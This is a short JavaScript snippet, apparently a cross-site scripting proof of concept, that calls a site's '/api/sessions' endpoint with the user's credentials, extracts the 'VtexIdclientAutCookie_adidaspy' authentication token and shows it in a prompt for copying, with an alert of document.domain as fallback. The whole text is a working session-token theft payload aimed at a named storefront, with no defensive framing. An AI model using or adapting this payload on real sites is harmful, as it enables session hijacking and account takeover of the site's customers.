fetch('/api/sessions?items=*', { credentials: 'include' })
  .then(r => r.json())
  .then(d => {
    const c = (d.namespaces && d.namespaces.cookie) || {}
    const token = c['VtexIdclientAutCookie_adidaspy']?.value
    if (!token) alert(document.domain)
    prompt('VtexIdclientAutCookie_adidaspy (copie com Ctrl+C)', token) // token inteiro no campo
  })
